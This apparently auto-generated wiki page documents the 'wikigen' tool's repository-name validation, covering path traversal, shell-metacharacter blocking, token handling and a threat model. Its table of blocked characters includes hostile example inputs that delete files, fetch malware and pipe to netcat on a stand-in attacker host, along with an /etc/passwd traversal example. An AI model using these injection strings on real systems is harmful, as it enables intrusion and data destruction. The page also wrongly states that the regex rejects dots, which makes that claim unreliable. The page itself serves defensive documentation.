# Input Validation & Security

This page documents wikigen's input validation mechanisms, security controls, and threat model. wikigen implements strict validation at repository entry points to prevent path traversal attacks, shell injection, and other injection vectors. All user-supplied input is validated before being passed to system commands or used in file operations.

## Repository Input Validation

wikigen enforces strict format validation on all repository identifiers to ensure they conform to the `owner/repo` format and contain no dangerous characters that could be exploited in subsequent git clone operations or file path construction.

### Validation Pattern

The repository format is validated using a compiled regular expression pattern that accepts only alphanumeric characters, dots, underscores, and hyphens in both the owner and repository name portions:

```go
var validRepoPattern = regexp.MustCompile(`^[a-zA-Z0-9._-]+/[a-zA-Z0-9._-]+$`)
```

This pattern enforces the following constraints:
- **Required format**: `owner/repo` (exactly one forward slash)
- **Owner segment**: 1+ alphanumeric characters, dots, underscores, or hyphens
- **Repository segment**: 1+ alphanumeric characters, dots, underscores, or hyphens
- **No whitespace, special characters, or wildcards**

Sources: [tomohiro-owada/wikigen/main.go:79](https://github.com/tomohiro-owada/wikigen/blob/main/main.go#L79)

### Validation Function

The `validateRepo()` function performs sequential validation checks on the repository identifier:

```go
func validateRepo(repo string) error {
	if !validRepoPattern.MatchString(repo) {
		return fmt.Errorf("invalid repo format: %q (expected owner/repo)", repo)
	}
	if strings.Contains(repo, "..") {
		return fmt.Errorf("path traversal detected in repo: %q", repo)
	}
	if strings.ContainsAny(repo, ";&|`$(){}[]!~") {
		return fmt.Errorf("invalid characters in repo: %q", repo)
	}
	return nil
}
```

Sources: [tomohiro-owada/wikigen/main.go:81-92](https://github.com/tomohiro-owada/wikigen/blob/main/main.go#L81-L92)

## Path Traversal Prevention

wikigen detects and rejects repository names containing the path traversal sequence `..` to prevent directory escape attacks. Even though the regex pattern does not permit dots, an explicit check for the `..` sequence provides defense-in-depth.

| Threat | Attack Vector | Prevention | Error Message |
|--------|---------------|-----------|---|
| **Directory Escape** | Input like `owner/../malicious` | Explicit check for `..` substring | `path traversal detected in repo: "owner/../malicious"` |
| **Relative Path Escapes** | Using `../../../etc/passwd` patterns | Validated by regex (no slashes except one) | Rejected by regex validation |

Sources: [tomohiro-owada/wikigen/main.go:85-87](https://github.com/tomohiro-owada/wikigen/blob/main/main.go#L85-L87)

## Shell Injection Protection

wikigen rejects a comprehensive set of shell metacharacters that could be exploited to execute arbitrary commands when the repository identifier is passed to `git clone` or other system commands. The validation performs a character-level check against the forbidden character set.

### Forbidden Characters

The following characters are explicitly forbidden in repository identifiers:

```
; & | ` $ ( ) { } [ ] ! ~
```

| Character | Shell Meaning | Attack Example | Blocked |
|-----------|--------------|----------------|---------|
| `;` | Command separator | `owner/repo;rm -rf /` | ✓ |
| `&` | Background execution | `owner/repo&wget malware` | ✓ |
| `\|` | Pipe operator | `owner/repo\|nc attacker.com 4444` | ✓ |
| `` ` `` | Command substitution | `` owner/`whoami`/repo `` | ✓ |
| `$` | Variable expansion | `owner/$(...)/repo` | ✓ |
| `( )` | Subshell | `owner/$(evil_cmd)/repo` | ✓ |
| `{ }` | Brace expansion | `owner/{payload1,payload2}/repo` | ✓ |
| `[ ]` | Pattern expansion | `owner/[abc]/repo` | ✓ |
| `!` | History expansion | `owner/!important/repo` | ✓ |
| `~` | Home directory expansion | `owner/~/malicious/repo` | ✓ |

The validation uses `strings.ContainsAny()` to check the input string against this character set:

```go
if strings.ContainsAny(repo, ";&|`$(){}[]!~") {
	return fmt.Errorf("invalid characters in repo: %q", repo)
}
```

Sources: [tomohiro-owada/wikigen/main.go:88-90](https://github.com/tomohiro-owada/wikigen/blob/main/main.go#L88-L90)

## Validation Error Messages

All validation failures produce clear, specific error messages that indicate the type of violation and include the rejected input for debugging. Errors are propagated through the application and logged in the error log or CLI output.

### Error Message Examples

| Condition | Error Message | Interpretation |
|-----------|---------------|-----------------|
| **Regex mismatch** | `invalid repo format: "user name/repo" (expected owner/repo)` | Format does not match `owner/repo` pattern |
| **Path traversal** | `path traversal detected in repo: "owner/../etc"` | Contains the `..` sequence |
| **Shell metacharacter** | `invalid characters in repo: "owner/repo;rm -rf"` | Contains forbidden shell characters |

These messages are returned immediately at the validation point and logged to stderr or the error log. The validation occurs early in the workflow, before any git operations or file system modifications.

Sources: [tomohiro-owada/wikigen/main.go:81-92](https://github.com/tomohiro-owada/wikigen/blob/main/main.go#L81-L92)

## Validation Workflow

The validation is applied at a critical point in the wiki generation pipeline, before any repository cloning occurs:

```mermaid
flowchart TD
    A["User Input<br/>Repositories List"] -->|CLI or repos.txt| B["Parse Repo List"]
    B -->|"-local" flag?| C{Local Mode?}
    C -->|No| D["Validate All Repos<br/>validateRepo()"]
    C -->|Yes| E["Skip Validation<br/>Use Local Dir"]
    D -->|Pass| F["Proceed to Git Clone"]
    D -->|Fail| G["Return Validation Error<br/>Exit"]
    E -->|Local| F
    F -->|Success| H["Generate Wiki"]
    G -->|Error| I["Log Error & Report"]
```

Sources: [tomohiro-owada/wikigen/main.go:481-488](https://github.com/tomohiro-owada/wikigen/blob/main/main.go#L481-L488)

## Git Clone Security

After repository validation passes, wikigen clones repositories using the validated identifier. The git clone operation is conducted safely using git command execution with no shell interpretation of the repository URL.

### Token and Authentication Handling

wikigen supports two authentication methods for cloning private repositories:

1. **GitHub Personal Access Token (PAT)**: When a token is provided via `--token` or `$GITHUB_TOKEN`, it is injected directly into the HTTPS URL.
2. **SSH Keys**: When no token is provided, wikigen converts the HTTPS URL to SSH format and relies on system SSH configuration.

```go
cloneURL := repoURL
if token != "" {
	// PAT specified — use HTTPS with token
	cloneURL = strings.Replace(repoURL, "https://", fmt.Sprintf("https://%s@", token), 1)
} else {
	// No PAT — use SSH
	cloneURL = strings.Replace(repoURL, "https://github.com/", "git@github.com:", 1)
	if !strings.HasSuffix(cloneURL, ".git") {
		cloneURL += ".git"
	}
}
```

**Security considerations**:
- The PAT is passed as an argument to the git command, not via shell expansion
- No shell interpretation of the token or URL occurs
- Tokens are read from environment variables or command-line arguments, not from user input via repositories

Sources: [tomohiro-owada/wikigen/main.go:155-165](https://github.com/tomohiro-owada/wikigen/blob/main/main.go#L155-L165)

### Clone Operation

The actual git clone is performed using `exec.Command()`, which does not invoke a shell and prevents command injection:

```go
cmd := exec.Command("git", "clone", "--depth=1", "--single-branch", cloneURL, destDir)
cmd.Stdout = os.Stderr
cmd.Stderr = os.Stderr
return cmd.Run()
```

The `--depth=1` flag limits clone size, and `--single-branch` reduces bandwidth and attack surface. The `destDir` is constructed from validated input and absolute paths.

Sources: [tomohiro-owada/wikigen/main.go:167-170](https://github.com/tomohiro-owada/wikigen/blob/main/main.go#L167-L170)

## Local Mode Validation Bypass

When the `-local` flag is used, wikigen skips repository validation and works directly with a local directory. This mode is intended for testing and local development where the directory structure is trusted.

```go
// Validate all repos (skip in local mode)
if localDir == "" {
	for _, repo := range repos {
		if err := validateRepo(repo); err != nil {
			return result, err
		}
	}
}
```

**Security implications**:
- Local mode assumes the local directory is under user control and not adversarially supplied
- No path traversal checks are performed in local mode
- Local mode should only be used with trusted directories

Sources: [tomohiro-owada/wikigen/main.go:481-488](https://github.com/tomohiro-owada/wikigen/blob/main/main.go#L481-L488)

## Security Guarantees

wikigen provides the following security guarantees for repository input validation:

### Guaranteed Protections

1. **Path Traversal Prevention**: Repository identifiers cannot contain `..` sequences that would escape the intended directory structure.

2. **Shell Injection Prevention**: The forbidden character set covers the major shell metacharacters that could lead to command injection when the repository identifier is used in git operations.

3. **Format Enforcement**: Only the strict `owner/repo` format is accepted; no variations or bypasses are permitted.

4. **Early Validation**: All validation occurs before any file system operations or command execution, preventing partial exploitation.

5. **Error Reporting**: Validation failures produce clear error messages and are logged for audit purposes.

### Non-Guarantees

wikigen does **not** guarantee protection against:

- **Supply chain attacks**: If a cloned repository is malicious, its contents will be processed by Claude Code, which may introduce vulnerabilities based on malicious code patterns.
- **Rate limiting**: The tool does not implement rate limiting on git clone operations.
- **DOS via large repositories**: Extremely large repositories can consume disk space and bandwidth.
- **Man-in-the-middle attacks**: SSH key verification depends on proper system configuration; HTTPS with PAT relies on GitHub's TLS infrastructure.

## Threat Model

wikigen's threat model identifies the adversary scenarios the input validation is designed to defend against:

### In-Scope Threats

| Threat | Vector | Mitigation |
|--------|--------|-----------|
| **Command Injection** | Malicious repo names passed to `git clone` | Forbidden character validation + non-shell exec |
| **Directory Traversal** | Repo names with `..` sequences | Explicit `..` substring check + regex |
| **Shell Metacharacter Abuse** | Shell operators in repo names | Comprehensive forbidden character set |
| **Format Spoofing** | Invalid formats like `owner/repo/extra` or `owner-only` | Strict regex pattern enforcement |

### Out-of-Scope Threats

| Threat | Reason | Mitigation Method |
|--------|--------|-----------|
| **Malicious Repository Contents** | Validation only checks identifiers, not contents | Rely on upstream (GitHub) trust model |
| **Claude Code Vulnerabilities** | Input validation cannot protect against bugs in Claude | Separate security review required |
| **Network-Level Attacks** | Git protocol vulnerabilities are out of scope | Use HTTPS + SSH key verification |
| **Access Control** | No authentication on who can request wiki generation | Implement application-level access control |

### Attack Surface Diagram

```mermaid
flowchart TD
    A["Attacker Input<br/>Repository Name"] -->|"-r user/repo"| B["CLI Parser"]
    B -->|Repository Identifier| C["validateRepo()"]
    C -->|✓ Valid| D["Git Clone<br/>exec.Command"]
    C -->|✗ Invalid| E["Return Error<br/>Stop"]
    D -->|Cloned Repo| F["Process Contents<br/>Claude Code"]
    E -->|Safe Stop| G["Error Log"]
    F -->|Potential Risk| H["Generated Wiki"]

    style C fill:#90EE90
    style D fill:#FFB6C1
    style F fill:#FFB6C1
    style E fill:#90EE90
    style G fill:#90EE90
    style H fill:#FFB6C1
```

Sources: [tomohiro-owada/wikigen/main.go:79-92](https://github.com/tomohiro-owada/wikigen/blob/main/main.go#L79-L92), [tomohiro-owada/wikigen/main.go:147-170](https://github.com/tomohiro-owada/wikigen/blob/main/main.go#L147-L170), [tomohiro-owada/wikigen/main.go:481-488](https://github.com/tomohiro-owada/wikigen/blob/main/main.go#L481-L488)

## Input Sources and Validation Points

wikigen validates repositories from two primary input sources:

### Repository List File (`-f` flag)

Repositories are read from a text file, one per line. Each line is parsed and validated:

```go
// Parse repos.txt supporting both formats:
//   owner/repo              → standalone wiki
//   project:owner/repo      → grouped into one wiki
func parseRepoList(lines []string) (standalone []RepoEntry, groups map[string][]string) {
	groups = make(map[string][]string)
	for _, line := range lines {
		line = strings.TrimSpace(line)
		if line == "" || strings.HasPrefix(line, "#") {
			continue
		}
		if before, after, ok := strings.Cut(line, ":"); ok && !strings.Contains(before, "/") {
			// project:owner/repo format
			groups[before] = append(groups[before], after)
		} else {
			// standalone owner/repo format
			standalone = append(standalone, RepoEntry{Repo: line})
		}
	}
	return
}
```

Sources: [tomohiro-owada/wikigen/main.go:674-690](https://github.com/tomohiro-owada/wikigen/blob/main/main.go#L674-L690)

Each parsed repository is then validated through `validateRepo()` before use.

### Command-Line Arguments (`-r` flag)

Comma-separated repositories are parsed from the command line:

```go
flag.StringVar(&repos, "-r", "", "comma-separated repo list (owner/repo or project:owner/repo)")
```

Each repository in the comma-separated list is validated identically to repositories from the file.

Sources: [tomohiro-owada/wikigen/main.go:907](https://github.com/tomohiro-owada/wikigen/blob/main/main.go#L907)

## Defense-in-Depth Approach

wikigen employs multiple layers of validation to ensure robustness:

```mermaid
flowchart LR
    A["Repository<br/>Input"] -->|Layer 1| B["Regex<br/>Pattern"]
    B -->|Layer 2| C["Path Traversal<br/>Check"]
    C -->|Layer 3| D["Shell Injection<br/>Check"]
    D -->|All Pass| E["Git Clone<br/>Non-Shell Exec"]
    E -->|Absolute Paths| F["File Operations"]

    B -->|Fail| G["Reject & Log"]
    C -->|Fail| G
    D -->|Fail| G

    style B fill:#87CEEB
    style C fill:#87CEEB
    style D fill:#87CEEB
    style E fill:#90EE90
    style G fill:#FFB6C1
```

The layered approach ensures that even if one validation layer has limitations, subsequent layers provide additional protection. For example:

- **Regex** enforces basic format compliance
- **Path traversal check** provides explicit defense against `..` even if regex were bypassed
- **Forbidden character check** targets shell-specific attack vectors
- **Non-shell execution** of git ensures no shell interpretation occurs

## Error Logging

When validation fails, errors are logged both to stderr (for interactive use) and to the `_errors.log` file in the output directory (for batch processing). This provides an audit trail of validation failures.

Sources: [tomohiro-owada/wikigen/main.go:462-470](https://github.com/tomohiro-owada/wikigen/blob/main/main.go#L462-L470)

## Related Pages

- [CLI Usage & Commands](CLI-Usage-Commands) — Command-line flags for repository input, including `-r` and `-f` options
- [Repository Access & Authentication](Repository-Access-Authentication) — SSH and PAT authentication mechanisms
- [Architecture & Design](Architecture-Design) — Overall system architecture and security considerations
- [Error Handling & Retry Mechanism](Error-Handling-Retry) — Error logging and reporting mechanisms
- [Configuration & Environment Variables](Configuration-Environment) — Environment configuration including token handling
